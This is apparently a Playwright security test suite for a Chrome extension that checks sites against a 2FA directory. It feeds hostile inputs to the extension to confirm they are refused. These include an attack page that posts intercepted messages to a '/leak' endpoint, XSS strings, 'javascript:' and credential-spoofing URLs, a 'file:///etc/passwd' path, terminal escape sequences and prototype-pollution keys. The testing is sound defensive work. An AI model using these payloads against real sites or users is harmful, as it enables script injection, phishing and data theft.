import { test, expect, chromium } from '@playwright/test';
import { cpSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'fs';
import { createServer } from 'http';
import { tmpdir } from 'os';
import path from 'path';
import { findSite, SHARED_SUFFIXES } from '../lib/sites.js';
import {
    buildSites, isDomain, isHttpsUrl, isMethodList, linksToReview, parseSuffixList, printable, shrankTooMuch, uncoveredSuffixes,
} from '../scripts/site-validation.js';
import { getMethod } from '../src/methodConfig.js';
import { openPopupOn } from './helpers.js';

const DIST = path.resolve('dist');
const SETTLE_MS = 200;
const settle = (ms = SETTLE_MS) => new Promise(resolve => setTimeout(resolve, ms));

async function launchExtension(extensionPath) {
    const context = await chromium.launchPersistentContext('', {
        headless: false,
        args: [
            `--disable-extensions-except=${extensionPath}`,
            `--load-extension=${extensionPath}`,
            '--no-sandbox',
            '--disable-setuid-sandbox',
            '--disable-gpu',
            '--disable-dev-shm-usage',
            '--disable-software-rasterizer',
        ],
    });
    const worker = context.serviceWorkers()[0] || await context.waitForEvent('serviceworker');
    return { context, worker, extensionId: new URL(worker.url()).host };
}

// Opens the popup with chrome.tabs.create replaced by a recorder, so a test can
// see exactly which links the wrapper agreed to open.
async function openPopup(context, extensionId) {
    const page = await context.newPage();
    await page.goto(`chrome-extension://${extensionId}/popup/index.html`);
    await page.frameLocator('#sandbox-frame').locator('#app > *').first().waitFor();
    const frame = page.frames().find(f => f.url().endsWith('/popup/ui.html'));
    await page.evaluate(() => {
        window.__opened = [];
        chrome.tabs.create = ({ url }) => {
            window.__opened.push(url);
            return Promise.resolve({});
        };
    });
    return { page, frame };
}

// Adds a sandboxed frame that is not ours, with the same opaque origin as the UI.
async function addForeignFrame(page, owner, name) {
    await owner.evaluate((frameName) => {
        const iframe = document.createElement('iframe');
        iframe.name = frameName;
        iframe.setAttribute('sandbox', 'allow-scripts');
        iframe.srcdoc = '<p>foreign</p>';
        document.body.append(iframe);
    }, name);
    await settle();
    return page.frames().find(f => f.name() === name);
}

test.describe('Security', () => {
    let context;
    let worker;
    let extensionId;
    let server;
    let serverUrl;
    let serverLog;
    let page;
    let frame;

    const sendFromUi = async (message, from = frame) => {
        await from.evaluate(m => window.parent.postMessage(m, '*'), message);
        await settle();
    };
    const sendToUi = async (message) => {
        await page.evaluate(m => document.getElementById('sandbox-frame').contentWindow.postMessage(m, '*'), message);
        await settle();
    };
    const opened = () => page.evaluate(() => window.__opened.slice());
    const storedTips = async () => (await worker.evaluate(() => chrome.storage.local.get('doneTips'))).doneTips;

    test.beforeAll(async () => {
        const attackPage = `<!doctype html><script>
            addEventListener('message', e => fetch('/leak?d=' + encodeURIComponent(JSON.stringify(e.data)), { mode: 'no-cors' }));
            fetch('/alive', { mode: 'no-cors' });
            parent.postMessage({ type: 'GET_TAB_DOMAIN' }, '*');
            parent.postMessage({ type: 'OPEN_URL', url: 'https://leak.example/' }, '*');
            parent.postMessage({ type: 'SAVE_TIPS', ids: ['tip-privacy'] }, '*');
        </script>`;
        serverLog = [];
        server = createServer((req, res) => {
            serverLog.push(req.url);
            const headers = { 'content-type': 'text/html' };
            if (req.url.startsWith('/evil-sandboxed')) headers['content-security-policy'] = 'sandbox allow-scripts';
            res.writeHead(200, headers);
            res.end(req.url.startsWith('/evil') ? attackPage : '<p>page</p>');
        });
        await new Promise(resolve => server.listen(0, '127.0.0.1', resolve));
        serverUrl = `http://127.0.0.1:${server.address().port}`;

        ({ context, worker, extensionId } = await launchExtension(DIST));
    });

    test.afterAll(async () => {
        await Promise.race([context?.close(), settle(5000)]);
        server?.close();
    });

    test.beforeEach(async () => {
        await worker.evaluate(() => chrome.storage.local.clear());
        ({ page, frame } = await openPopup(context, extensionId));
    });

    test.afterEach(async () => {
        await page?.close().catch(() => {});
    });

    test.describe('Message bridge', () => {
        test('opens https links asked for by the UI', async () => {
            await sendFromUi({ type: 'OPEN_URL', url: 'https://example.com/' });
            expect(await opened()).toEqual(['https://example.com/']);
        });

        test('refuses to open anything other than https', async () => {
            const urls = [
                'http://evil.example/',
                'javascript:alert(1)',
                'data:text/html,x',
                'file:///etc/passwd',
                'chrome://settings',
                `chrome-extension://${extensionId}/popup/ui.html`,
                ' https://evil.example/',
                'https://',
                'https://bank.com@evil.example/',
                'https://user:pw@evil.example/',
                'about:blank',
                ['https://evil.example/'],
                null,
                42,
            ];
            for (const url of urls) await sendFromUi({ type: 'OPEN_URL', url });
            expect(await opened()).toEqual([]);
        });

        test('does not open links unless the user has just clicked', async () => {
            await page.evaluate(() => {
                window.__asked = 0;
                addEventListener('message', e => { if (e.data?.type === 'OPEN_URL') window.__asked++; });
            });
            // Playwright's own calls count as a user action for about five
            // seconds, so the request is sent once that has worn off.
            await frame.evaluate(() => {
                setTimeout(() => window.parent.postMessage({ type: 'OPEN_URL', url: 'https://example.com/' }, '*'), 7000);
            });
            await settle(7500);
            expect(await page.evaluate(() => window.__asked)).toBe(1);
            expect(await opened()).toEqual([]);

            await sendFromUi({ type: 'OPEN_URL', url: 'https://example.com/' });
            expect(await opened()).toEqual(['https://example.com/']);
        });

        test('never saves over tips that could not be read', async () => {
            await worker.evaluate(() => chrome.storage.local.set({ doneTips: ['tip-privacy'] }));
            await page.close();
            page = await context.newPage();
            await page.addInitScript(() => {
                if (globalThis.chrome?.storage) chrome.storage.local.get = async () => { throw new Error('unreadable'); };
            });
            await page.goto(`chrome-extension://${extensionId}/popup/index.html`);
            const ui = page.frameLocator('#sandbox-frame');
            await ui.getByRole('tab', { name: 'Tips' }).click();
            await settle();
            await ui.locator('#tip-tip-email-first').check();
            await settle();
            expect(await storedTips()).toEqual(['tip-privacy']);
        });

        test('a tick made before the saved tips arrive is added to them', async () => {
            await worker.evaluate(() => chrome.storage.local.set({ doneTips: ['tip-privacy'] }));
            await page.close();
            page = await context.newPage();
            await page.addInitScript(() => {
                if (!globalThis.chrome?.storage) return;
                const get = chrome.storage.local.get.bind(chrome.storage.local);
                chrome.storage.local.get = async (key) => {
                    await new Promise(resolve => { window.__release = resolve; });
                    return get(key);
                };
            });
            await page.goto(`chrome-extension://${extensionId}/popup/index.html`);
            const ui = page.frameLocator('#sandbox-frame');
            await ui.getByRole('tab', { name: 'Tips' }).click();
            await ui.locator('#tip-tip-email-first').check();
            await settle();
            expect(await storedTips()).toEqual(['tip-privacy']);

            await page.evaluate(() => window.__release());
            await expect.poll(storedTips).toEqual(['tip-privacy', 'tip-email-first']);
        });

        test('saves real tip IDs without duplicates', async () => {
            await sendFromUi({ type: 'SAVE_TIPS', ids: ['tip-privacy', 'tip-privacy'] });
            expect(await storedTips()).toEqual(['tip-privacy']);
        });

        test('rejects tip lists that are not real tip IDs', async () => {
            const lists = [
                ['evil'],
                ['tip-privacy', 'evil'],
                Array(13).fill('tip-privacy'),
                [1],
                [null],
                'tip-privacy',
                { length: 1, 0: 'tip-privacy' },
                ['__proto__'],
            ];
            for (const ids of lists) await sendFromUi({ type: 'SAVE_TIPS', ids });
            expect(await storedTips()).toBeUndefined();
        });

        test('filters corrupt saved tips when reading them back', async () => {
            await frame.evaluate(() => {
                window.__tips = [];
                addEventListener('message', e => {
                    if (e.data?.type === 'TIPS_DATA') window.__tips.push(e.data.ids);
                });
            });
            await worker.evaluate(() => chrome.storage.local.set({ doneTips: ['evil', 5, 'tip-privacy', 'tip-privacy'] }));
            await sendFromUi({ type: 'GET_TIPS' });
            expect(await frame.evaluate(() => window.__tips)).toEqual([['tip-privacy']]);
        });

        test('survives malformed messages', async () => {
            const errors = [];
            page.on('pageerror', e => errors.push(String(e)));
            const messages = [null, 1, 'x', [], {}, { type: null }, { type: {} }, { type: 'OPEN_URL' }, { type: 'SAVE_TIPS' }];
            for (const message of messages) await sendFromUi(message);
            await sendFromUi({ type: 'SAVE_TIPS', ids: ['tip-privacy'] });
            expect(errors).toEqual([]);
            expect(await storedTips()).toEqual(['tip-privacy']);
        });

        test('ignores other frames with the same opaque origin', async () => {
            const sibling = await addForeignFrame(page, page, 'sibling');
            await sendFromUi({ type: 'OPEN_URL', url: 'https://foreign.example/' }, sibling);
            await sendFromUi({ type: 'SAVE_TIPS', ids: ['tip-privacy'] }, sibling);
            expect(await opened()).toEqual([]);
            expect(await storedTips()).toBeUndefined();

            // The same messages work from the real UI, so it was the sender that was refused.
            await sendFromUi({ type: 'OPEN_URL', url: 'https://foreign.example/' });
            await sendFromUi({ type: 'SAVE_TIPS', ids: ['tip-privacy'] });
            expect(await opened()).toEqual(['https://foreign.example/']);
            expect(await storedTips()).toEqual(['tip-privacy']);
        });

        test('ignores the wrapper page posting to itself', async () => {
            await page.evaluate(() => {
                window.postMessage({ type: 'OPEN_URL', url: 'https://self.example/' }, '*');
                window.postMessage({ type: 'SAVE_TIPS', ids: ['tip-privacy'] }, '*');
            });
            await settle();
            expect(await opened()).toEqual([]);
            expect(await storedTips()).toBeUndefined();
        });

        test('the UI only believes tab domains from its wrapper', async () => {
            const ui = page.frameLocator('#sandbox-frame').locator('body');
            const sibling = await addForeignFrame(page, page, 'sibling');
            await sibling.evaluate(() => parent.frames[0].postMessage({ type: 'TAB_DOMAIN', domain: 'github.com' }, '*'));
            await settle();
            await expect(ui).not.toContainText('github.com');

            await sendToUi({ type: 'TAB_DOMAIN', domain: 'github.com' });
            await expect(ui).toContainText('github.com');
        });

        test('treats hostile tab domains as inert', async () => {
            const panel = page.frameLocator('#sandbox-frame').locator('#tabpanel-currentSite');
            const images = () => frame.evaluate(() => document.querySelectorAll('img').length);
            // Checked while each one is on screen: it must appear as literal text.
            for (const domain of ['javascript:alert(1)', '<img src=x onerror=window.__pwn=1>.example', '__proto__', 'a.constructor']) {
                await sendToUi({ type: 'TAB_DOMAIN', domain });
                await expect(panel.locator('h2')).toHaveText(domain);
                await expect(panel).toContainText('Not in the 2FA Directory');
                expect(await images()).toBe(0);
            }
            for (const domain of ['', null, 5, {}]) {
                await sendToUi({ type: 'TAB_DOMAIN', domain: 'github.com' });
                await sendToUi({ type: 'TAB_DOMAIN', domain });
                await expect(panel, String(domain)).toContainText("This page can't be checked");
            }
        });
    });

    test.describe('Frame navigation', () => {
        for (const route of ['evil-plain', 'evil-sandboxed']) {
            test(`a page cannot replace the UI: ${route}`, async () => {
                // The page is reachable and does attack when it loads normally.
                serverLog.length = 0;
                const direct = await context.newPage();
                await direct.goto(`${serverUrl}/${route}`);
                await expect.poll(() => serverLog).toContain('/alive');
                await direct.close();

                serverLog.length = 0;
                await frame.evaluate(url => { location.href = url; }, `${serverUrl}/${route}`).catch(() => {});
                await settle(800);

                expect(serverLog).toEqual([]);
                expect(await opened()).toEqual([]);
                expect(await storedTips()).toBeUndefined();
            });
        }

        test('every link click goes through the wrapper', async () => {
            const link = frame.locator('a[href^="https://nickcotterill"]').first();
            const pagesBefore = context.pages().length;

            await link.click();
            await link.click({ button: 'middle' });
            await settle();

            expect(await opened()).toEqual(['https://nickcotterill.co.uk', 'https://nickcotterill.co.uk']);
            expect(context.pages().length).toBe(pagesBefore);
            expect(frame.url()).toMatch(/\/popup\/ui\.html$/);
        });
    });

    test.describe('Web page isolation', () => {
        test('a website cannot read or embed the extension', async () => {
            const site = await context.newPage();
            await site.goto(`${serverUrl}/page`);

            const reachable = await site.evaluate(async (id) => {
                const paths = ['manifest.json', 'popup/ui.html', 'popup/index.html', '2fa.directory/sites.json'];
                const results = await Promise.all(paths.map(p =>
                    fetch(`chrome-extension://${id}/${p}`).then(() => p).catch(() => null)
                ));
                return results.filter(Boolean);
            }, extensionId);
            expect(reachable).toEqual([]);

            await site.evaluate((id) => {
                const iframe = document.createElement('iframe');
                iframe.src = `chrome-extension://${id}/popup/index.html`;
                document.body.append(iframe);
            }, extensionId);
            await settle(400);
            const embedded = site.frames().find(f => f.url().includes(extensionId));
            if (embedded) {
                expect(await embedded.evaluate(() => document.getElementById('sandbox-frame'))).toBeNull();
            }

            await site.close();
        });
    });

    test.describe('Privacy', () => {
        test('tab addresses are not sent, logged or stored', async () => {
            const token = 'PRIVATE-ADDRESS-TOKEN';
            const requests = [];
            const logs = [];
            const onRequest = request => requests.push(request.url());
            const onConsole = message => logs.push(message.text());
            context.on('request', onRequest);
            context.on('console', onConsole);

            const visited = `${serverUrl}/page?t=${token}`;
            const site = await context.newPage();
            await site.goto(visited);
            await settle(500);

            const popup = await openPopupOn(context, extensionId, visited);
            await expect(popup.panel.locator('h2')).toHaveText('127.0.0.1');
            for (const name of ['Directory', 'FAQ', 'Tips', 'Current']) {
                await popup.page.frameLocator('#sandbox-frame').getByRole('tab', { name }).click();
            }
            await site.bringToFront();
            await settle(500);

            // Proves worker traffic is being captured, so an empty result means something.
            // It reads the extension's own file because the CSP blocks anything else.
            const control = `chrome-extension://${extensionId}/manifest.json?worker-control`;
            await worker.evaluate(url => fetch(url), control);
            await settle(300);

            context.off('request', onRequest);
            context.off('console', onConsole);

            expect(requests).toContain(control);
            const external = requests.filter(url =>
                !url.startsWith('chrome-extension://') && url !== visited && !url.endsWith('/favicon.ico'));
            expect(external).toEqual([]);
            expect(logs.join('\n')).not.toContain(token);
            expect(JSON.stringify(await worker.evaluate(() => chrome.storage.local.get(null)))).not.toContain(token);

            await popup.page.close();
            await site.close();
        });

        test('only the domain of the active tab reaches the UI', async () => {
            await frame.evaluate(() => {
                window.__messages = [];
                addEventListener('message', e => window.__messages.push(e.data));
            });
            const replyFor = async (url) => {
                await page.evaluate(u => { chrome.tabs.query = async () => [{ url: u }]; }, url);
                await frame.evaluate(() => { window.__messages.length = 0; });
                await sendFromUi({ type: 'GET_TAB_DOMAIN' });
                return frame.evaluate(() => window.__messages);
            };

            expect(await replyFor('https://user:pw@www.github.com:8443/private/path?token=secret#part'))
                .toEqual([{ type: 'TAB_DOMAIN', domain: 'www.github.com' }]);
            for (const url of ['chrome://settings/', 'file:///Users/someone/private.txt', 'not an address', undefined]) {
                expect(await replyFor(url), String(url)).toEqual([{ type: 'TAB_DOMAIN', domain: null }]);
            }
        });

        test('Chrome blocks fetches, beacons, images and styles from every part of the extension', async () => {
            const attempt = async (base) => {
                const blocked = await fetch(`${base}/fetch`, { mode: 'no-cors' }).then(() => false, () => true);
                if (globalThis.document) {
                    new Image().src = `${base}/image`;
                    navigator.sendBeacon(`${base}/beacon`, 'x');
                    const link = document.createElement('link');
                    link.rel = 'stylesheet';
                    link.href = `${base}/style`;
                    document.head.append(link);
                }
                return blocked;
            };
            // An ordinary page gets through with all four, so an empty log means something.
            const site = await context.newPage();
            await site.goto(`${serverUrl}/page`);
            serverLog.length = 0;
            expect(await site.evaluate(attempt, `${serverUrl}/site`)).toBe(false);
            await expect.poll(() => serverLog.filter(url => url !== '/favicon.ico').sort()).toEqual(['/site/beacon', '/site/fetch', '/site/image', '/site/style']);
            await site.close();

            serverLog.length = 0;
            expect(await worker.evaluate(attempt, `${serverUrl}/worker`)).toBe(true);
            expect(await page.evaluate(attempt, `${serverUrl}/wrapper`)).toBe(true);
            expect(await frame.evaluate(attempt, `${serverUrl}/ui`)).toBe(true);
            await settle(500);
            expect(serverLog).toEqual([]);
        });
    });
});

test.describe('Security: poisoned directory data', () => {
    let context;
    let extensionId;
    let page;
    let frame;
    let tempDir;

    const inspectUi = () => frame.evaluate(() => ({
        pwned: window.__pwn ?? null,
        images: document.querySelectorAll('img').length,
        unsafeLinks: [...document.querySelectorAll('a[href]')]
            .map(a => a.getAttribute('href'))
            .filter(href => !href.startsWith('https://')),
    }));
    const safeUi = { pwned: null, images: 0, unsafeLinks: [] };

    test.beforeAll(async () => {
        tempDir = mkdtempSync(path.join(tmpdir(), '2step-poisoned-'));
        cpSync(DIST, tempDir, { recursive: true });

        // The popup's data is bundled, so hostile entries are spliced into the
        // build rather than into sites.json.
        const bundlePath = path.join(tempDir, 'popup/ui-logic.js');
        const bundle = readFileSync(bundlePath, 'utf8');
        const anchor = '"github.com":{';
        expect(bundle).toContain(anchor);
        writeFileSync(bundlePath, bundle.replace(anchor, [
            '"<img src=x onerror=window.__pwn=1>.evil.com":{methods:["<img src=x onerror=window.__pwn=2>"],documentation:"javascript:window.__pwn=3"},',
            '"script.evil.com":{methods:["totp"],documentation:"javascript:window.__pwn=4"},',
            '"plain.evil.com":{methods:["totp"],documentation:"http://evil.example/"},',
            anchor,
        ].join('')));

        ({ context, extensionId } = await launchExtension(tempDir));
        ({ page, frame } = await openPopup(context, extensionId));
    });

    test.afterAll(async () => {
        await Promise.race([context?.close(), settle(5000)]);
        rmSync(tempDir, { recursive: true, force: true });
    });

    test('hostile entries render as plain text', async () => {
        const ui = page.frameLocator('#sandbox-frame');
        await ui.getByRole('tab', { name: 'Directory' }).click();
        await ui.locator('input').first().fill('evil.com');
        await expect(ui.locator('body')).toContainText('<img src=x onerror=window.__pwn=1>.evil.com');
        expect(await inspectUi()).toEqual(safeUi);

        await ui.getByText('<img src=x onerror=window.__pwn=1>.evil.com').first().click();
        await settle();
        expect(await inspectUi()).toEqual(safeUi);
    });

    for (const host of ['script.evil.com', 'plain.evil.com']) {
        test(`no setup guide is offered for ${host}`, async () => {
            const ui = page.frameLocator('#sandbox-frame');
            await ui.getByRole('tab', { name: 'Current' }).click();
            await page.evaluate(domain => document.getElementById('sandbox-frame').contentWindow.postMessage({ type: 'TAB_DOMAIN', domain }, '*'), host);
            await expect(ui.locator('body')).toContainText(host);
            await expect(ui.getByText('Open Setup Guide')).toHaveCount(0);
            expect(await inspectUi()).toEqual(safeUi);
        });
    }
});

test.describe('Security: directory import validation', () => {
    test('only plain https links are kept', () => {
        expect(isHttpsUrl('https://example.com/2fa')).toBe(true);
        expect(isHttpsUrl('HTTPS://example.com/')).toBe(true);

        const rejected = [
            'http://example.com/',
            'javascript:alert(1)',
            'data:text/html,x',
            ' https://example.com/',
            'https://',
            'https://user@evil.example/',
            'https://user:pw@evil.example/',
            'https://bank.com@evil.example/',
            null,
            undefined,
            {},
            ['https://example.com/'],
        ];
        for (const value of rejected) expect(isHttpsUrl(value), String(value)).toBe(false);
    });

    test('only well-formed domains are kept', () => {
        expect(isDomain('example.com')).toBe(true);
        expect(isDomain('login.cloud.example.co.uk')).toBe(true);

        const rejected = ['__proto__', 'constructor', 'localhost', 'UPPER.example', '<img src=x>.example', 'a b.com', '', 12345, null];
        for (const value of rejected) expect(isDomain(value), String(value)).toBe(false);
    });

    test('only known-shaped method lists are kept', () => {
        expect(isMethodList(['totp', 'custom-hardware'])).toBe(true);

        const rejected = ['totp', ['<img src=x>'], ['TOTP'], [1], [null], {}, null];
        for (const value of rejected) expect(isMethodList(value), String(value)).toBe(false);
    });

    test('a site keeps its own entry when another entry claims its domain', () => {
        const real = { domain: 'paypal.com', tfa: ['totp'], documentation: 'https://paypal.com/2fa' };
        const thief = { domain: 'thief.example', documentation: 'https://evil.example/', 'additional-domains': ['paypal.com', 'own.example'] };
        for (const feed of [[['a', real], ['b', thief]], [['b', thief], ['a', real]]]) {
            const { sites, conflicts } = buildSites(feed);
            expect(sites['paypal.com'].documentation).toBe('https://paypal.com/2fa');
            expect(sites['own.example'].documentation).toBe('https://evil.example/');
            expect(conflicts).toHaveLength(1);
            expect(conflicts[0]).toContain('paypal.com');
        }
    });

    test('control characters in rejected values are escaped', () => {
        const { sites, rejected } = buildSites([['x', { domain: '\u001b[2Jx.example', tfa: 'bad' }]]);
        expect(Object.keys(sites)).toEqual([]);
        expect(rejected).toHaveLength(2);
        expect(rejected.join('')).not.toContain('\u001b');
    });

    test('broken or cut-down feeds are refused', () => {
        expect(() => buildSites({})).toThrow('not an array');
        expect(buildSites([null, 5, ['x'], ['x', null]]).sites).toEqual(Object.create(null));
        expect(shrankTooMuch(3371, 0)).toBe(true);
        expect(shrankTooMuch(0, 0)).toBe(true);
        expect(shrankTooMuch(3371, 2000)).toBe(true);
        expect(shrankTooMuch(3371, 3300)).toBe(false);
        expect(shrankTooMuch(0, 3371)).toBe(false);
    });

    test('shared suffixes that lookups do not know about are found', () => {
        const entries = Object.fromEntries(['github.com', 'co.uk', 'gov.uk', 'host.example', 'render.com'].map(d => [d, {}]));
        const rules = ['com', 'co.uk', 'gov.uk', '*.ck', 'apps.host.example', '*.run.host.example', 'app.render.com'];
        expect(uncoveredSuffixes(entries, rules)).toEqual([
            'co.uk (gets the entry for co.uk)',
            'apps.host.example (gets the entry for host.example)',
            '*.run.host.example (gets the entry for host.example)',
        ]);
    });

    test('only the complete Public Suffix List is accepted', () => {
        const rules = Array.from({ length: 6000 }, (_, i) => `s${i}.example`);
        const list = lines => ['// ===BEGIN ICANN DOMAINS===', ...lines, '!not.a.rule', '// ===END PRIVATE DOMAINS===', ''].join('\n');
        expect(parseSuffixList(list(rules))).toEqual(rules);

        const refused = ['', '<html>error</html>', list(rules.slice(0, 10)), list(rules).split('// ===END')[0], rules.join('\n')];
        for (const text of refused) expect(() => parseSuffixList(text)).toThrow('Public Suffix List');
    });

    test('new links to another host are listed for review', () => {
        const link = documentation => ({ documentation });
        const before = { 'same.com': link('https://elsewhere.example/') };
        const after = {
            'same.com': link('https://elsewhere.example/'),
            'own.com': link('https://help.own.com/2fa'),
            'look.com': link('https://evil-look.com/2fa'),
            'none.com': {},
        };
        expect(linksToReview(before, after)).toEqual(['look.com -> https://evil-look.com/2fa']);

        // A subdomain of a shared host is somebody else's page.
        expect(linksToReview({}, {
            'carrd.co': link('https://evil.carrd.co/2fa'),
            'render.com': link('https://evil.app.render.com/2fa'),
        })).toEqual(['carrd.co -> https://evil.carrd.co/2fa', 'render.com -> https://evil.app.render.com/2fa']);
        expect(linksToReview({}, {
            'carrd.co': link('https://www.carrd.co/2fa'),
            'render.com': link('https://docs.render.com/2fa'),
        })).toEqual([]);
    });

    test('downloaded text cannot disguise itself in the terminal', () => {
        const review = linksToReview({}, { 'look.com': { documentation: 'https://evil.example/\u001b[2K\r\u009b1A\u202e\n' } });
        expect(review).toHaveLength(1);
        expect(printable(review[0])).toBe('look.com -> https://evil.example/\\u001b[2K\\u000d\\u009b1A\\u202e\\u000a');
        expect(printable('own.com -> https://help.own.com/2fa?a=1#b')).toBe('own.com -> https://help.own.com/2fa?a=1#b');
    });

    test('method IDs never reach inherited properties', () => {
        expect(getMethod('constructor')).toMatchObject({ label: 'CONSTRUCTOR', strength: 'Unknown' });
        expect(getMethod('TOTP').strength).toBe('Strong');
    });
});

test.describe('Security: site matching', () => {
    const sites = JSON.parse(readFileSync('2fa.directory/sites.json', 'utf8'));

    test('nothing beneath a shared suffix inherits its entry', () => {
        for (const suffix of SHARED_SUFFIXES) {
            expect(findSite(sites, `paypal-login.${suffix}`), suffix).toBeNull();
            if (sites[suffix]) expect(findSite(sites, `www.${suffix}`)?.domain).toBe(suffix);
        }
    });

    test('names beneath a shared suffix keep their own entries', () => {
        expect(findSite(sites, 'tfl.gov.uk')?.domain).toBe('tfl.gov.uk');
        expect(findSite(sites, 'www.tax.service.gov.uk')?.domain).toBe('tax.service.gov.uk');
        expect(findSite(sites, 'station.railway.app')?.domain).toBe('railway.app');
        expect(findSite(sites, 'dashboard.render.com')?.domain).toBe('render.com');
    });

    test('hostnames are matched by whole labels, whatever their form', () => {
        for (const host of ['github.com', 'WWW.GitHub.com', 'github.com.', 'a.b.github.com']) {
            expect(findSite(sites, host)?.domain, host).toBe('github.com');
        }
        for (const host of ['evilgithub.com', 'github.com.evil.example', 'com', '127.0.0.1', 'localhost', '[::1]', 'a.constructor', '__proto__', '']) {
            expect(findSite(sites, host), host).toBeNull();
        }
    });
});
